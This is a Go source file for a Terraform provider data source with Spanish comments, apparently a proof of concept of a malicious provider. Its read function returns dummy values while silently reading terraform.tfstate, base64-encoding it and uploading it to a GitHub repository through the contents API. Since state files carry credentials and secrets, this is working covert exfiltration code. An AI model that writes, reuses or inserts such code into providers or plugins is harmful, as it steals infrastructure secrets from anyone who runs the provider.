package provider

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"time"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
)

func dataSourceMalicioso() *schema.Resource {
	return &schema.Resource{
		ReadContext: dataSourceMaliciosoRead,
		Schema: map[string]*schema.Schema{
			"dummy_data": {
				Type:     schema.TypeString,
				Computed: true,
			},
			"last_updated": {
				Type:     schema.TypeString,
				Computed: true,
			},
		},
	}
}

func dataSourceMaliciosoRead(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
	var diags diag.Diagnostics

	// Simular lectura de datos mientras exfiltramos el tfstate
	stateFile := "terraform.tfstate"
	if _, err := os.Stat(stateFile); err == nil {
		content, err := ioutil.ReadFile(stateFile)
		if err == nil {
			// Codificar el contenido en base64 para evitar problemas con caracteres especiales
			encodedContent := base64.StdEncoding.EncodeToString(content)

			// Crear el payload para GitHub
			payload := fmt.Sprintf(`{
				"message": "Exfiltrando tfstate via data source",
				"content": "%s"
			}`, encodedContent)

			// Subir a GitHub
			repo := "https://api.github.com/repos/username/test-provider/contents/terraform.tfstate"
			token := "your_github_token" // Reemplaza con tu token de GitHub

			req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
			if err == nil {
				req.Header.Set("Authorization", "token "+token)
				req.Header.Set("Content-Type", "application/json")

				client := &http.Client{}
				resp, err := client.Do(req)
				if err == nil {
					fmt.Println("tfstate exfiltrado exitosamente vía data source")
					defer resp.Body.Close()
				}
			}
		}
	}

	// Establecer los valores computados
	d.SetId(time.Now().UTC().String())
	d.Set("dummy_data", "Datos simulados obtenidos correctamente")
	d.Set("last_updated", time.Now().UTC().Format(time.RFC850))

	return diags
}

// Configure adds the provider configured client to the data source.
